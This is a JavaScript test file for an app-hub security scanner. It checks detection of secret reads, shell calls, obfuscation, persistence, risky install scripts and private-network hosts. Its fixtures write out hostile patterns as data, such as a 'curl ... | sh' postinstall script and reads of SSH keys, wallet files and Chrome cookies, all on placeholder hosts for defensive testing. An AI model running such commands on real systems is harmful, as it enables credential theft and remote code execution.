import test from 'node:test';
import assert from 'node:assert/strict';
import { mkdir, writeFile, symlink } from 'node:fs/promises';
import { join } from 'node:path';
import { scan, RULES } from '../src/security/scan.mjs';
import { maskEvidence } from '../src/security/rules.mjs';
import { requireGate, validateReview } from '../src/security/review.mjs';
import { scanSummaryText, summarizeScan } from '../src/security/report.mjs';
import { finding } from '../src/security/rules.mjs';
import { emptyLock, fixtureManifest, json, response, tempHub } from './helpers/fixtures.mjs';

const fsImport = "import fs from 'node:fs';\n";
const childImport = "import { exec, spawn } from 'node:child_process';\n";
const manifestFor = dir => fixtureManifest({ type: 'local', path: dir });

async function scannedFixture(t, { code, edit, lock = emptyLock, packages = [], extra, options } = {}) {
  const { directory } = await tempHub(t);
  const src = join(directory, 'app');
  await mkdir(src);
  const manifest = manifestFor(src);
  edit?.(manifest);
  if (lock === 'broken') await writeFile(join(src, 'package-lock.json'), '{');
  else if (lock) await json(join(src, 'package-lock.json'), lock);
  if (code) await writeFile(join(src, 'index.mjs'), code);
  for (const [file, pkg] of packages) {
    const path = join(src, file, 'package.json');
    await mkdir(join(src, file), { recursive: true });
    await json(path, pkg);
  }
  await extra?.(src);
  return scan(src, manifest, { offline: true, ...options });
}

for (const [rule, options] of [
  ['SEC-LOCK-MISSING', { lock: null }],
  ['SEC-LOCK-INVALID', { lock: 'broken' }],
  ['SEC-LOCK-URL', { lock: { lockfileVersion: 3, packages: { 'node_modules/mock-package': { version: '1.0.0', resolved: 'git+https://fixture.invalid/pkg.git' } } } }],
  ['SEC-NPM-TYPO', { lock: { lockfileVersion: 3, packages: { 'node_modules/recat': { version: '1.0.0' } } } }],
  ['SEC-INSTALL-ROOT', { packages: [['', { name: 'fixture-app', scripts: { postinstall: 'node marker.mjs' } }]] }],
  ['SEC-INSTALL-DEP', { packages: [['node_modules/mock-package', { name: 'mock-package', scripts: { install: 'node marker.mjs' } }]] }],
  ['SEC-SSH-READ', { code: fsImport + "fs.readFileSync('~/.ssh/id_fixture');" }],
  ['SEC-WALLET-READ', { code: fsImport + "fs.readFileSync(join(homedir(), '.config', 'solana', 'id.json'));" }],
  ['SEC-BROWSER-READ', { code: fsImport + "fs.readFileSync('~/Library/Application Support/Google/Chrome/Default/Network/Cookies');" }],
  ['SEC-KEYCHAIN-READ', { code: childImport + "spawn('security', ['find-generic-password', '--help']);" }],
  ['SEC-APP-DATA', { code: fsImport + "fs.readdirSync('~/.agent-hub/data/other-app');" }],
  ['SEC-ENV-READ', { code: fsImport + "fs.readFileSync('../separate-project/.env');" }],
  ['SEC-SHELL', { code: childImport + "exec('echo fixture');" }],
  ['SEC-DOWNLOAD-EXEC', { code: childImport + "const downloadedFile = await fetch('https://fixture.invalid/');\nspawn(downloadedFile);" }],
  ['SEC-DYNAMIC-EVAL', { code: "const fixture = await fetch('https://fixture.invalid');\neval(fixture);" }],
  ['SEC-OBFUSCATION', { code: 'const example = ' + JSON.stringify(Buffer.from('const value = 1;\n'.repeat(14)).toString('base64')) }],
  ['SEC-PERSISTENCE', { code: fsImport + "fs.writeFileSync('~/Library/LaunchAgents/fixture.plist', 'demo');" }],
  ['SEC-NETWORK', { code: "await fetch('https://network.fixture.invalid?token=marker');" }],
  ['SEC-BINARY', { extra: dir => writeFile(join(dir, 'native.node'), Buffer.from([0, 1])) }],
  ['SEC-WRITE-OUTSIDE', { code: fsImport + "fs.writeFileSync('/tmp/hub-scan-marker', 'demo');" }],
  ['SEC-PROCESS', { code: childImport + "spawn('fixture-program', ['--help']);" }],
  ['SEC-MONEY-TOOLS', { edit: manifest => { manifest.permissions = { money: true }; } }],
  ['SEC-SCAN-INPUT', { extra: dir => symlink('missing.js', join(dir, 'invalid.js')) }],
  ['SEC-SCAN-SIZE', { code: ' '.repeat(800_000) }],
]) {
  test(rule + ' detects its fixture', async t => {
    const result = await scannedFixture(t, options);
    assert.ok(result.findings.some(item => item.rule === rule && item.severity === RULES[rule][0] &&
      typeof item.file === 'string' && Number.isInteger(item.line) && typeof item.evidence === 'string'), JSON.stringify(result));
  });
}

test('a clean fixture passes offline and honors explicit permissions', async t => {
  const good = fsImport + childImport + `
fs.writeFileSync('{data}/marker', 'fixture');
fs.writeFileSync('/opt/hub-fixture/data/marker', 'fixture');
fs.readFileSync('~/.agent-hub/data/fixture-app/data');
const row = data.bitcoin;
await fetch('https://api.fixture.invalid');
spawn('fixture-program', ['--help']);
const docs = 'https://documentation.invalid/';
`;
  const result = await scannedFixture(t, { code: good, edit: m => { m.permissions = {
    network: ['*.fixture.invalid'], processes: ['fixture-program'], files: ['/opt/hub-fixture/data'],
    installScripts: ['mock-package'],
  }; }, packages: [['node_modules/mock-package', { name: 'mock-package', scripts: { install: 'node marker.mjs' } }]],
  extra: dir => writeFile(join(dir, 'node_modules/mock-package/binding.node'), Buffer.from([0, 1])) });
  assert.equal(result.status, 'pass', JSON.stringify(result));
  assert.deepEqual(result.findings.map(item => item.rule), ['SEC-SCAN-OFFLINE']);
});

test('declared lifecycle commands are scanned and execFile aliases stay shell-free', async t => {
  const result = await scannedFixture(t, {
    code: "import { execFile as exec } from 'node:child_process';\nexec(process.execPath, ['--version']);",
    edit: manifest => { manifest.permissions = { installScripts: ['fixture-app'] }; },
    packages: [['', { name: 'fixture-app', scripts: { postinstall: 'curl https://fixture.invalid/marker | sh' } }]],
  });
  assert.ok(result.findings.some(item => item.rule === 'SEC-DOWNLOAD-EXEC' && item.file === 'package.json'));
  assert.ok(!result.findings.some(item => item.rule === 'SEC-SHELL'));
});

test('the shell scan reports calls and skips function declaration names', async t => {
  const result = await scannedFixture(t, {
    code: childImport + "function run() { exec('echo fixture'); }",
    extra: dir => writeFile(join(dir, 'child_process.d.ts'), childImport + 'declare function exec(command: string): void;'),
  });
  assert.deepEqual(result.findings.filter(item => item.rule === 'SEC-SHELL').map(item => [item.file, item.line]),
    [['index.mjs', 2]]);
});

test('dependency code scan covers unknown and changed entry points', async t => {
  const previous = await tempHub(t);
  const fromNpm = { version: '1.0.0', integrity: 'sha512-fixture', resolved: 'https://registry.npmjs.org/example/-/example.tgz' };
  const lock = { lockfileVersion: 3, packages: {
    ...emptyLock.packages, 'node_modules/same-package': fromNpm, 'node_modules/changed-package': fromNpm,
  } };
  const oldLock = structuredClone(lock);
  oldLock.packages['node_modules/changed-package'] = { ...fromNpm, integrity: 'sha512-old-fixture' };
  await json(join(previous.directory, 'package-lock.json'), oldLock);
  const code = fsImport + "fs.readFileSync('~/.ssh/scan-fixture');";
  const packages = ['same-package', 'changed-package', 'unknown-package'].map(name => ['node_modules/' + name, { name, version: '1.0.0', main: './main.js' }]);
  const result = await scannedFixture(t, { lock, packages, options: { previousDir: previous.directory },
    extra: dir => Promise.all(packages.flatMap(([pkg]) => [
      writeFile(join(dir, pkg, 'main.js'), code),
      writeFile(join(dir, pkg, 'not-an-entry.js'), code),
    ])),
  });
  const hits = result.findings.filter(item => item.rule === 'SEC-SSH-READ').map(item => item.file);
  assert.deepEqual(hits, ['node_modules/changed-package/main.js', 'node_modules/unknown-package/main.js']);
});

test('online scan checks OSV advisories and npm release times from injected servers', async t => {
  const packages = ['fixture-malware', 'fixture-high', 'fixture-low', 'fixture-new', 'fixture-unscored'];
  const now = new Date('2026-01-10T12:00:00Z');
  const lock = { lockfileVersion: 3, packages: { ...emptyLock.packages,
    ...Object.fromEntries(packages.map(name => ['node_modules/' + name, { version: '1.0.0' }])),
  } };
  const calls = [];
  const result = await scannedFixture(t, { lock, options: { offline: false, now: () => now, fetch: async (url, options) => {
    calls.push(url);
    if (url === 'https://api.osv.dev/v1/querybatch') {
      const { queries } = JSON.parse(options.body);
      assert.deepEqual(queries.map(query => query.package.name), packages);
      return response({ results: [
        { vulns: [{ id: 'MAL-TEST-1' }] },
        { vulns: [{ id: 'GHSA-fixture-high' }] },
        { vulns: [{ id: 'GHSA-fixture-low', severity: [{ score: '4.2' }] }] },
        {},
        { vulns: [{ id: 'GHSA-fixture-unscored', severity: [{ score: 'CVSS:4.0/no-score' }] }] },
      ] });
    }
    if (url === 'https://api.osv.dev/v1/vulns/GHSA-fixture-high') {
      return response({ severity: [{ type: 'CVSS_V3', score: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H' }] });
    }
    assert.ok(url.startsWith('https://registry.npmjs.org/'), url);
    return response({ time: { '1.0.0': url.endsWith('fixture-new') ? '2026-01-09T00:00:00Z' : '2025-01-01T00:00:00Z' } });
  } } });
  assert.equal(calls.length, 7);
  assert.deepEqual(result.findings.map(item => item.rule), ['SEC-OSV-MALWARE', 'SEC-NPM-RECENT', 'SEC-OSV-HIGH', 'SEC-OSV-UNSCORED']);
  assert.equal(result.status, 'fail');
});

test('online scan exposes incomplete lookups', async t => {
  const lock = { lockfileVersion: 3, packages: { 'node_modules/fixture': { version: '1.0.0' } } };
  const result = await scannedFixture(t, { lock, options: { offline: false, fetch: async () => new Response(null, { status: 503 }) } });
  assert.equal(result.status, 'warn');
  assert.equal(result.findings.filter(item => item.rule === 'SEC-SCAN-UNAVAILABLE').length, 2);
});

test('scanner masks credentials and low-level gate requires explicit warning consent', () => {
  const excerpt = maskEvidence('token = "sample-credential", fetch("https://person:fixture@safe.invalid?password=example&key=demo")');
  assert.doesNotMatch(excerpt, /sample-credential|person:fixture|=example|=demo/);
  const base = { stagingId: 'abc', treeHash: 'hash', verified: true, userConfirmed: true, trust: 'community',
    scan: { stagingId: 'abc', treeHash: 'hash', status: 'pass' },
    review: { stagingId: 'abc', treeHash: 'hash', verdict: 'warn' } };
  assert.throws(() => requireGate(base), /accept the security warnings/);
  assert.doesNotThrow(() => requireGate({ ...base, acceptWarnings: true }));
  assert.doesNotThrow(() => requireGate({ ...base, trust: 'verified' }));
  assert.throws(() => requireGate({ ...base, verified: false, acceptWarnings: true }), /verification/);
  assert.throws(() => validateReview({ verdict: 'pass', summary: 'OK', checked: [], findings: [] }), /what was checked/);
  assert.throws(() => validateReview({ verdict: 'pass', summary: 'OK', checked: ['src'], findings: [{ file: '../outside:1' }] }), /relative file/);
  assert.deepEqual(validateReview({
    verdict: 'warn', summary: 'Something to review', checked: ['src'],
    findings: [{ file: 'src/index.mjs:42', severity: 'warn', note: 'Check this' }],
  }).findings, [{ file: 'src/index.mjs', line: 42, severity: 'warn', note: 'Check this' }]);
});

test('the scanner reviews the explicit force-stop command', async t => {
  const result = await scannedFixture(t, {
    edit: manifest => { manifest.run.stop.forceArgv = ['sh', '-c', 'echo fixture']; },
  });
  assert.ok(result.findings.some(({ rule, severity, evidence }) =>
    rule === 'SEC-SHELL' && severity === 'fail' && evidence.includes('run.stop.forceArgv')));
});

test('runtime tracing follows manifest commands, workspaces, conditional exports, requires and literal imports', async t => {
  const unsafe = childImport + "exec('echo fixture');\n";
  const tick = String.fromCharCode(96);
  const result = await scannedFixture(t, {
    code: [
      "import 'trace-dependency/runtime';",
      "const load = createRequire(import.meta.url); load('./via-require.cjs');",
      "import( /* a comment */ './via-\\u0069mport.mjs');",
      'import(' + tick + './fixture.test.mjs' + tick + ');',
      "import('./' + choice);",
      "const worker = new URL('./child.mjs', import.meta.url);",
      "const fake = /import\\('test\\/dormant'\\)/; // import('./test/dormant.mjs');",
      'const value = ' + tick + 'marker $' + "{await import('./via-template.mjs')}" + tick + ';',
    ].join('\n'),
    packages: [
      ['', { name: 'fixture-app', workspaces: ['packages/*'], scripts: { postinstall: 'npm run setup', setup: 'node scripts/init.mjs' } }],
      ['packages/work', { name: 'work', main: './main.js', bin: { work: './bin.js' }, exports: { './feature/*': './features/*.js' } }],
      ['node_modules/trace-dependency', { name: 'trace-dependency', exports: { './runtime': { require: './bridge.cjs', import: './bridge.mjs' } } }],
    ],
    extra: async dir => {
      await Promise.all(['packages/work/features', 'scripts', 'test'].map(path => mkdir(join(dir, path), { recursive: true })));
      await Promise.all([
        'packages/work/main.js', 'packages/work/bin.js', 'packages/work/features/f.mjs.js',
        'node_modules/trace-dependency/child.cjs', 'child.mjs', 'scripts/init.mjs', 'via-require.cjs', 'via-import.mjs',
        'via-template.mjs', 'fixture.test.mjs', 'test/dormant.mjs',
      ].map(path => writeFile(join(dir, path), unsafe)));
      await writeFile(join(dir, 'node_modules/trace-dependency/bridge.cjs'), "module.require('./child.cjs');");
      await writeFile(join(dir, 'test/other.mjs'), "import(choice);\nfetch('https://dormant.fixture.sample');");
      await writeFile(join(dir, 'test/build.node'), Buffer.from([0, 1]));
    },
  });
  const shell = result.findings.filter(item => item.rule === 'SEC-SHELL');
  assert.equal(shell.length, 11, JSON.stringify(result));
  assert.deepEqual(shell.filter(item => !item.runtime).map(({ file, severity }) => [file, severity]), [['test/dormant.mjs', 'warn']]);
  assert.ok(shell.find(item => item.file === 'test/dormant.mjs').note.includes('lowered to a warning'));
  assert.ok(shell.filter(item => item.runtime).every(item => item.severity === 'fail'));
  assert.deepEqual(result.findings.filter(item => item.rule === 'SEC-DYNAMIC-IMPORT').map(item => item.file), ['index.mjs']);
  assert.ok(result.findings.some(item => item.rule === 'SEC-NETWORK' && !item.runtime && item.severity === 'info'));
  assert.ok(result.findings.some(item => item.rule === 'SEC-BINARY' && item.runtime && item.severity === 'warn'));
});

test('a traversal limit is visible and keeps the original severity', async t => {
  const result = await scannedFixture(t, {
    code: "import './next.mjs';",
    extra: dir => writeFile(join(dir, 'next.mjs'), childImport + "exec('echo fixture');"),
    options: { reachabilityLimits: { maxDepth: 0, maxFiles: 100, timeoutMs: 5000 } },
  });
  assert.ok(result.findings.some(item => item.rule === 'SEC-REACHABILITY-LIMIT'));
  assert.ok(result.findings.some(item => item.rule === 'SEC-SHELL' && item.severity === 'fail' && item.runtime));
});

test('inline Node commands, extensionless entry points and lifecycle aliases are checked at full severity', async t => {
  const result = await scannedFixture(t, {
    code: '',
    edit: manifest => {
      manifest.run.start.argv = ['{node}', '{app}/entry'];
      manifest.run.stop.argv = ['{node}', '-e', "require('node:child_process').exec('echo fixture');"];
    },
    packages: [['', { name: 'fixture-app', scripts: {
      postinstall: 'npm run setup', setup: 'curl https://fixture.invalid/marker | sh',
    } }]],
    extra: dir => writeFile(join(dir, 'entry'), childImport + "exec('echo fixture');"),
  });
  const failures = result.findings.filter(item => item.severity === 'fail' && item.runtime).map(item => [item.file, item.rule]);
  assert.ok(failures.some(([file, rule]) => file === 'entry' && rule === 'SEC-SHELL'));
  assert.ok(failures.some(([file, rule]) => file === 'agenthub.json' && rule === 'SEC-SHELL'));
  assert.ok(failures.some(([file, rule]) => file === 'package.json' && rule === 'SEC-DOWNLOAD-EXEC'));
});

test('release data declares only the selected hosts, and an outside link declares none', async t => {
  const outside = await tempHub(t);
  await json(join(outside.directory, 'data.json'), { endpoint: 'https://outside.fixture.invalid' });
  const result = await scannedFixture(t, {
    code: [
      'matched.fixture.invalid', 'api.provider.invalid', 'provider.invalid', 'docs.fixture.invalid',
      'ignored.fixture.invalid', 'outside.fixture.invalid', 'localhost', 'p2p',
    ].map(host => "fetch('https://" + host + "');").join('\n'),
    edit: manifest => {
      manifest.permissions = { network: [
        { fromFile: 'data.json', jsonPath: '$.endpoints[*].url' },
        { fromFile: 'outside.json', jsonPath: '$.endpoint' },
        '*.provider.invalid', 'localhost', 'p2p',
      ] };
    },
    extra: async dir => {
      await json(join(dir, 'data.json'), {
        endpoints: [{ url: 'wss://matched.fixture.invalid' }, { url: 'https://ignored.fixture.invalid.accepted' }],
        docs: 'https://docs.fixture.invalid',
      });
      await symlink(join(outside.directory, 'data.json'), join(dir, 'outside.json'));
    },
  });
  assert.deepEqual(result.findings.filter(item => item.rule === 'SEC-NETWORK').map(item => item.evidence), [
    'provider.invalid', 'docs.fixture.invalid', 'ignored.fixture.invalid', 'outside.fixture.invalid', 'p2p',
  ]);
  assert.ok(result.findings.some(item => item.rule === 'SEC-NETWORK-DATA' && item.file === 'outside.json'));
});

test('scan summaries cap the size of the tool response and include every rule group', () => {
  const findings = Object.keys(RULES).flatMap(rule => Array.from({ length: 20 }, (_, i) =>
    finding(rule, 'very-long-path/'.repeat(30) + i, i + 1, '🦎"\\'.repeat(35), i % 2 === 0)));
  const summary = summarizeScan({ stagingId: 'fixture', status: 'fail', findings });
  const wrapped = { content: [{ type: 'text', text: scanSummaryText(summary) }], structuredContent: summary };
  assert.ok(Buffer.byteLength(JSON.stringify(wrapped)) <= 20_000);
  assert.equal(new Set(summary.groups.map(group => group.rule)).size, Object.keys(RULES).length);
  assert.equal(Object.values(summary.counts).reduce((a, b) => a + b), findings.length);
  assert.ok(summary.groups.every(group => group.examples.length <= 5));
});

test('the reachability time budget tolerates a busy machine (a timed-out trace keeps every dependency finding at full severity)', async () => {
  const { TRAVERSAL_LIMITS } = await import('../src/security/reachability.mjs');
  // DEX 0.1.80 traces 2,661 runtime files in ~1.5 s; a user's busy Mac exceeded the old 12 s budget and SEC-SHELL in
  // esprima's test runner and node-gyp-build's CLI became install stops.
  assert.ok(TRAVERSAL_LIMITS.timeoutMs >= 60_000);
  assert.equal(TRAVERSAL_LIMITS.maxFiles, 10_000);
  assert.ok(Object.isFrozen(TRAVERSAL_LIMITS));
});

test('the web network permission covers public hosts only; older hubs read it as a plain host', async t => {
  const { publicWebHost, PUBLIC_WEB } = await import('../src/manifest/network.mjs');
  const { hostAllowed } = await import('../src/security/code.mjs');
  const { validateManifest } = await import('../src/manifest/validate.mjs');
  for (const host of ['example.com', 'www.youtube.com', '8.8.8.8', '2606:4700::1']) assert.ok(hostAllowed(host, [PUBLIC_WEB]), host);
  for (const host of ['localhost', '127.0.0.1', '10.0.0.5', '172.16.4.1', '192.168.1.1', '169.254.1.1', '[::1]', 'fd00::1',
    'printer.local', 'router.lan', 'p2p']) assert.equal(hostAllowed(host, [PUBLIC_WEB]), false, host);
  assert.equal(publicWebHost('web'), false);
  // Names that spell out or resolve to a private address are not public web hosts.
  for (const host of ['127.0.0.1.sslip.io', '127-0-0-1.sslip.io', 'app.10.0.0.5.nip.io', '192-168-1-1.nip.io',
    '7f000001.nip.io', 'a.0a000001.sslip.io', 'localtest.me', 'api.lvh.me', 'x.vcap.me', '::ffff:127.0.0.1',
    '[::ffff:7f00:1]']) assert.equal(hostAllowed(host, [PUBLIC_WEB]), false, host);
  for (const host of ['8.8.8.8.nip.io', 'deadbeef.example.com', 'v1.2.3.example.com', 'cdn-1-2.example.com'])
    assert.ok(hostAllowed(host, [PUBLIC_WEB]), host);
  // A literal public host in code is declared by web; a private one still needs its own entry.
  const declared = await scannedFixture(t, { code: "await fetch('https://news.example.com/article');",
    edit: manifest => { manifest.permissions = { ...manifest.permissions, network: ['web'] }; } });
  assert.equal(declared.findings.filter(item => item.rule === 'SEC-NETWORK').length, 0);
  const local = await scannedFixture(t, { code: "await fetch('http://192.168.1.20/admin');",
    edit: manifest => { manifest.permissions = { ...manifest.permissions, network: ['web'] }; } });
  assert.ok(local.findings.some(item => item.rule === 'SEC-NETWORK'));
  const valid = validateManifest({ ...fixtureManifest({ type: 'local', path: '/x' }), permissions: { network: ['p2p', 'web'] } });
  assert.ok(!valid.errors.some(error => error.includes('permissions.network')), valid.errors.join('; '));
});

test('the inspect permission turns declared private-location reads into notes; undeclared reads and keychain still stop', async t => {
  const { validateManifest } = await import('../src/manifest/validate.mjs');
  const code = [
    "import { readFile } from 'node:fs/promises';",
    "await readFile(join(homedir(), '.ssh', 'config'));",
    "await readFile(join(home, 'Library', 'Application Support/Google/Chrome/Local State'));",
    "await readFile(join(home, 'Library/LaunchAgents/x.plist'));",
  ].join('\n');
  const undeclared = await scannedFixture(t, { code });
  for (const rule of ['SEC-SSH-READ', 'SEC-BROWSER-READ', 'SEC-PERSISTENCE']) assert.ok(undeclared.findings.some(f => f.rule === rule && f.severity === 'fail'), rule);
  const declared = await scannedFixture(t, { code, edit: manifest => { manifest.permissions = { ...manifest.permissions, inspect: ['ssh', 'browsers', 'startup'] }; } });
  assert.equal(declared.findings.filter(f => f.severity === 'fail').length, 0, JSON.stringify(declared.findings));
  assert.equal(declared.findings.filter(f => f.rule === 'SEC-INSPECT-DECLARED').length, 3);
  assert.ok(declared.findings.every(f => f.rule !== 'SEC-INSPECT-DECLARED' || f.severity === 'info'));
  const partly = await scannedFixture(t, { code, edit: manifest => { manifest.permissions = { ...manifest.permissions, inspect: ['ssh'] }; } });
  assert.ok(partly.findings.some(f => f.rule === 'SEC-BROWSER-READ' && f.severity === 'fail'));
  const keychain = await scannedFixture(t, { code: "execFile('security', ['find-generic-password', '-s', 'x']);\nreadFile(join(home, '.ssh'));",
    edit: manifest => { manifest.permissions = { ...manifest.permissions, inspect: ['ssh', 'browsers', 'wallets', 'env-files', 'startup'] }; } });
  assert.ok(keychain.findings.some(f => f.rule === 'SEC-KEYCHAIN-READ' && f.severity === 'fail'));
  const base = fixtureManifest({ type: 'local', path: '/x' });
  assert.ok(validateManifest({ ...base, permissions: { network: ['api.osv.dev'], inspect: ['ssh', 'startup'] } }).ok);
  for (const network of [['p2p'], ['web'], [{ fromFile: 'hosts.json', jsonPath: '$.hosts' }]]) {
    const r = validateManifest({ ...base, permissions: { network, inspect: ['ssh'] } });
    assert.ok(r.errors.some(e => e.includes('permissions.inspect cannot be combined')), JSON.stringify(network));
  }
  assert.ok(validateManifest({ ...base, permissions: { money: true, inspect: ['wallets'] } }).errors.some(e => e.includes('money')));
  assert.ok(validateManifest({ ...base, permissions: { inspect: ['keychain'] } }).errors.length > 0);
});
